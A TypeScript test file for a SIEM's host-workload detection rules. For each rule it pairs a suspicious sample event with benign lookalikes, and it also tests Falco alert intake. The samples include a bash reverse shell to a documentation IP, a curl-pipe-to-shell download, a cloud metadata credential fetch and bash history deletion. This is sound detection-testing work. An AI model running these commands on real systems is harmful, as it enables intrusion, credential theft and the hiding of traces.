import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { WORKLOAD_RULES } from '../src/security/siem/workload-rules';
import { siemRuleMatchesSearch, type SiemRule, type SiemSignalList } from '../src/shared/siem';
import type { WorkloadOverview } from '../src/shared/workload';
import { bootIntake } from './intake-helpers';

type Json = Record<string, any>;
type Harness = Awaited<ReturnType<typeof bootIntake>>;

const MIN = 60_000;
const now = Date.now();

const started = (process: Json, more: Json = {}): Json => ({
  evt: { name: 'process_start', category: 'process' },
  process: { pid: 4100, parent_pid: 4000, parent_name: 'bash', ancestors: ['bash', 'sshd', 'systemd'], terminal: false, ...process },
  usr: { name: 'root', id: 0 },
  ...more,
});
const file = (what: string, path: string, more: Json = {}): Json => ({
  evt: { name: what, category: 'file' },
  ...more,
  file: { path, kind: 'startup', sha256: 'ab'.repeat(32), size: 120, mode: '0644', owner: 'root', group: 'root', ...more.file },
});

/** For each rule: what must raise a signal, and similar things that happen on every healthy host. */
const CASES: Record<string, { bad: Json; fine: Json[] }> = {
  'workload-remote-shell': {
    bad: started({ name: 'python3.12', executable: '/usr/bin/python3.12', command_line: 'python3 -c …' }, { network: { destination: { ip: '203.0.113.9', port: 4444 } } }),
    fine: [
      started({ name: 'bash', executable: '/usr/bin/bash', command_line: 'bash' }),
      started({ name: 'sshd', executable: '/usr/sbin/sshd', command_line: 'sshd: ada' }, { network: { destination: { ip: '203.0.113.9', port: 51000 } } }),
    ],
  },
  'workload-web-server-shell': {
    bad: started({ name: 'dash', executable: '/usr/bin/dash', command_line: 'sh -c id', parent_name: 'php-fpm8.2' }),
    fine: [started({ name: 'dash', executable: '/usr/bin/dash', command_line: 'sh -c id', parent_name: 'cron' }), started({ name: 'nginx', executable: '/usr/sbin/nginx', parent_name: 'nginx' })],
  },
  'workload-database-shell': {
    bad: started({ name: 'sh', executable: '/bin/sh', command_line: 'sh -c id', parent_name: 'postgres' }),
    fine: [started({ name: 'postgres', executable: '/usr/lib/postgresql/16/bin/postgres', parent_name: 'postgres' })],
  },
  'workload-temporary-program': {
    bad: started({ name: 'x', executable: '/dev/shm/x', command_line: '/dev/shm/x', from_temp: true }),
    fine: [
      started({ name: 'preinst', executable: '/var/tmp/preinst', from_temp: true, ancestors: ['dpkg', 'apt-get', 'bash'] }),
      started({ name: 'main', executable: '/tmp/go-build881/b001/exe/main', from_temp: true }),
    ],
  },
  'workload-fileless-program': {
    bad: started({ name: 'memfd:x', executable: '/memfd:x', deleted: true }),
    fine: [started({ name: 'runc', executable: '/usr/bin/runc', deleted: true })],
  },
  'workload-preloaded-library': { bad: file('file_create', '/etc/ld.so.preload'), fine: [file('file_write', '/etc/ld.so.conf')] },
  'workload-sudo-rights-changed': {
    bad: file('file_create', '/etc/sudoers.d/90-mallory'),
    fine: [file('file_write', '/etc/sudoers', { package_update: true })],
  },
  'workload-accounts-changed': { bad: file('file_write', '/etc/shadow'), fine: [file('file_write', '/etc/passwd', { package_update: true }), file('file_write', '/etc/hosts')] },
  'workload-sign-in-settings-changed': { bad: file('file_write', '/etc/ssh/sshd_config.d/10-root.conf'), fine: [file('file_write', '/etc/ssh/ssh_known_hosts')] },
  'workload-cron-changed': { bad: file('file_create', '/var/spool/cron/crontabs/www-data'), fine: [file('file_write', '/etc/cron.daily/apt-compat', { package_update: true })] },
  'workload-service-changed': { bad: file('file_create', '/etc/systemd/system/updater.service'), fine: [file('file_create', '/etc/systemd/system/nginx.service', { package_update: true })] },
  'workload-shell-profile-changed': { bad: file('file_write', '/root/.bashrc'), fine: [file('file_write', '/etc/resolv.conf')] },
  'workload-system-program-replaced': {
    bad: file('file_write', '/usr/bin/ps', { file: { kind: 'programs' } }),
    fine: [file('file_write', '/usr/bin/ps', { package_update: true, file: { kind: 'programs' } }), file('file_write', '/usr/local/bin/deploy', { file: { kind: 'programs' } })],
  },
  'workload-setuid-added': {
    bad: file('file_attributes', '/usr/bin/find', { file: { kind: 'programs', mode: '4755', setuid: true } }),
    fine: [file('file_attributes', '/usr/bin/find', { file: { kind: 'programs' } })],
  },
  'workload-kernel-module': {
    bad: { evt: { name: 'module_load', category: 'kernel' }, kernel: { module: 'diamorphine', unsigned: true, foreign: true } },
    fine: [{ evt: { name: 'module_load', category: 'kernel' }, kernel: { module: 'nf_tables', unsigned: false, foreign: false } }],
  },
  'workload-new-port': {
    bad: { evt: { name: 'listen', category: 'network' }, network: { local: { ip: '0.0.0.0', port: 6666 }, reach: 'network' }, process: { name: 'nc' } },
    fine: [{ evt: { name: 'listen', category: 'network' }, network: { local: { ip: '127.0.0.1', port: 6667 }, reach: 'this machine' }, process: { name: 'nc' } }],
  },
  'workload-installed-in-container': {
    bad: started({ name: 'apk', executable: '/sbin/apk', command_line: 'apk add curl' }, { container: { id: '0123456789ab' } }),
    fine: [started({ name: 'apt-get', executable: '/usr/bin/apt-get', command_line: 'apt-get update' })],
  },
  'workload-container-shell': {
    bad: started({ name: 'bash', executable: '/bin/bash', terminal: true }, { container: { id: '0123456789ab' } }),
    fine: [started({ name: 'bash', executable: '/bin/bash', terminal: true }), started({ name: 'sh', executable: '/bin/sh' }, { container: { id: '0123456789ab' } })],
  },
  'workload-credentials-from-metadata': {
    bad: started({ name: 'curl', executable: '/usr/bin/curl', command_line: 'curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/' }),
    fine: [started({ name: 'curl', executable: '/usr/bin/curl', command_line: 'curl http://169.254.169.254/latest/user-data', ancestors: ['cloud-init', 'systemd'] })],
  },
  'workload-traces-removed': {
    bad: started({ name: 'rm', executable: '/usr/bin/rm', command_line: 'rm -f /root/.bash_history' }),
    fine: [started({ name: 'rm', executable: '/usr/bin/rm', command_line: 'rm -rf /srv/app/cache' })],
  },
  'workload-downloaded-script': {
    bad: started({ name: 'bash', executable: '/usr/bin/bash', command_line: 'bash -c curl -fsSL http://203.0.113.9/a | sh' }),
    fine: [started({ name: 'curl', executable: '/usr/bin/curl', command_line: 'curl -fsS https://example.com/health' })],
  },
  'workload-attack-tool': { bad: started({ name: 'nmap', executable: '/usr/bin/nmap', command_line: 'nmap 10.0.0.0/16' }), fine: [started({ name: 'ping', executable: '/usr/bin/ping' })] },
  'linux-reverse-shell': {
    bad: started({ name: 'bash', executable: '/usr/bin/bash', command_line: 'bash -c bash -i >& /dev/tcp/203.0.113.9/4444 0>&1' }),
    fine: [started({ name: 'bash', executable: '/usr/bin/bash', command_line: 'bash -c echo done > /dev/null' })],
  },
  'linux-crypto-miner': { bad: started({ name: 'xmrig', executable: '/opt/xmrig' }), fine: [started({ name: 'node', executable: '/usr/bin/node' })] },
  'linux-authorized-keys-modified': { bad: file('file_create', '/root/.ssh/authorized_keys', { file: { kind: 'login' } }), fine: [file('file_write', '/root/.ssh/known_hosts')] },
};

let h: Harness;
let rules: SiemRule[];

/** As the agent sends it: one JSON line as the message, with the time in it. */
const line = (host: string, event: Json, at = now - 2 * MIN) => ({ message: JSON.stringify({ timestamp: at, status: 'info', message: 'Something happened', ...event }), hostname: host, ddsource: 'workload' });

const falco = (host: string, priority: string) => ({
  hostname: host,
  output: `${priority} A shell was spawned in a container with an attached terminal (user=root container_id=0123456789ab)`,
  output_fields: { 'container.id': '0123456789ab', 'container.name': 'web', 'proc.cmdline': 'bash', 'proc.name': 'bash', 'proc.pname': '<NA>', 'user.name': 'root', 'user.uid': 0 },
  priority,
  rule: 'Terminal shell in container',
  source: 'syscall',
  tags: ['container', 'mitre_execution', 'shell'],
  time: new Date(now - 2 * MIN).toISOString(),
});

async function send(list: Json[]) {
  const res = await h.send('POST', '/api/v2/logs', list, { key: h.key });
  expect(res.statusCode, res.body).toBeLessThan(300);
}

const overview = async (from: number, to: number) => (await h.api('GET', `/workload/overview?from=${from}&to=${to}`)) as WorkloadOverview;

beforeAll(async () => {
  h = await bootIntake();
  const events = Object.entries(CASES).flatMap(([key, { bad, fine }]) => [line(`bad-${key}`, bad), ...fine.map((event) => line(`fine-${key}`, event))]);
  await send([
    ...events,
  ]);
  // Falco posts one alert at a time to the address it was given, so the key is part of that address.
  for (const alert of [falco('bad-workload-falco', 'Warning'), falco('fine-workload-falco', 'Notice')]) {
    const res = await h.opsvorn.app.inject({ method: 'POST', url: `/v1/input/${h.key}`, headers: { 'content-type': 'application/json' }, payload: alert });
    expect(res.statusCode, res.body).toBe(200);
  }
  const run = await h.api('POST', '/security/run');
  expect(run.errors).toEqual([]);
  rules = (await h.api('GET', '/security/rules')).rules;
}, 120_000);

afterAll(async () => {
  await h?.close();
});

describe('rules for workload events', () => {
  it('has an example for every rule', () => {
    expect(WORKLOAD_RULES.map((r) => r.key).filter((key) => !CASES[key] && key !== 'workload-falco')).toEqual([]);
  });

  it('finds the whole workload pack from the overview link and by its name or stable key', () => {
    const expected = WORKLOAD_RULES.map((r) => r.key).sort();
    const matches = (q: string) => rules.filter((r) => siemRuleMatchesSearch(r, q)).map((r) => r.key).sort();
    expect(matches(' WORKLOAD ')).toEqual(expected);
    expect(matches('Programs and files')).toEqual(expected);
    expect(matches('workload-falco')).toEqual(['workload-falco']);
    expect(matches('not-a-rule')).toEqual([]);
  });

  it.each([...Object.keys(CASES), 'workload-falco'])('%s', async (key) => {
    const rule = rules.find((r) => r.key === key)!;
    const { signals } = (await h.api('GET', `/security/signals?rule=${rule.id}&limit=200`)) as SiemSignalList;
    const hosts = signals.flatMap((s) => s.entities.filter((e) => e.type === 'host').map((e) => e.value));
    expect(hosts).toContain(`bad-${key}`);
    expect(hosts.filter((host) => host.startsWith('fine-'))).toEqual([]);
  });
});

describe('alerts from Falco', () => {
  it('reads what Falco posts itself', async () => {
    const search = (query: string) => h.api('POST', '/logs/search', { query, from: now - 30 * MIN, to: now });
    const { logs } = await search('source:falco @rule_tags:mitre_execution @process.name:bash -@process.parent_name:* @container.id:0123456789ab @priority:Warning');
    expect(logs).toHaveLength(1);
    expect(logs[0]).toMatchObject({
      message: 'Warning A shell was spawned in a container with an attached terminal (user=root container_id=0123456789ab)',
      status: 'warn',
      host: 'bad-workload-falco',
      attributes: { evt: { name: 'falco_alert', source: 'syscall' }, rule: 'Terminal shell in container', usr: { name: 'root', id: 0 } },
    });
  });
});

describe('overview', () => {
  it('counts events per host and shows what the agent reported', async () => {
    const report = (running: number, more: Json = {}) => ({
      evt: { name: 'workload_report', category: 'agent' },
      workload: { programs: 3, repeated: 0, skipped: 2, ended_unseen: 5, running, files: 640, method: 'proc', rights: 'own', seconds: 300, kernel: '6.8.0-45-generic', ...more },
    });
    await send([
      line('web-1', report(90), now - 9 * MIN),
      line('web-1', report(97, { rights: 'all', method: 'audit' }), now - 4 * MIN),
      line('web-1', started({ name: 'ls', executable: '/usr/bin/ls' }), now - 3 * MIN),
      line('web-1', file('file_write', '/etc/hosts'), now - 3 * MIN),
      line('web-1', started({ name: 'date', executable: '/usr/bin/date' }), now - 90 * MIN),
    ]);
    const seen = await overview(now - 30 * MIN, now);
    expect(seen.hosts.find((host) => host.host === 'web-1')).toEqual({
      host: 'web-1',
      reportedAt: now - 4 * MIN,
      method: 'audit',
      rights: 'all',
      kernel: '6.8.0-45-generic',
      running: 97,
      files: 640,
      missed: 7,
      events: { programs: 1, files: 1, network: 0, kernel: 0 },
      signals: 0,
      severity: null,
    });
    const total = (points: [number, number][]) => points.reduce((sum, [, n]) => sum + n, 0);
    expect(total(seen.series.points.programs)).toBe(seen.events.programs);
    expect(total(seen.series.points.files)).toBe(seen.events.files);
    expect(seen.events.programs).toBe(seen.hosts.reduce((sum, host) => sum + host.events.programs, 0));
  });

  it('puts the hosts with the worst open signals first and forgets signals that were put away', async () => {
    const before = await overview(now - 30 * MIN, now);
    expect(before.hosts[0].severity).toBe('critical');
    const host = 'bad-workload-preloaded-library';
    const signal = before.signals.find((s) => s.host === host)!;
    expect(signal).toMatchObject({ title: expect.stringContaining('Library set to load'), severity: 'critical', status: 'open' });
    await h.api('PATCH', `/security/signals/${signal.id}`, { status: 'archived', archiveReason: 'false_positive' });
    const after = await overview(now - 30 * MIN, now);
    expect(after.openSignals).toBe(before.openSignals - 1);
    expect(after.hosts.find((x) => x.host === host)).toMatchObject({ signals: 0, severity: null });
  });

  it('refuses ranges that end before they start', async () => {
    const res = await h.apiRaw('GET', `/workload/overview?from=${now}&to=${now - MIN}`);
    expect(res.statusCode).toBe(400);
  });
});
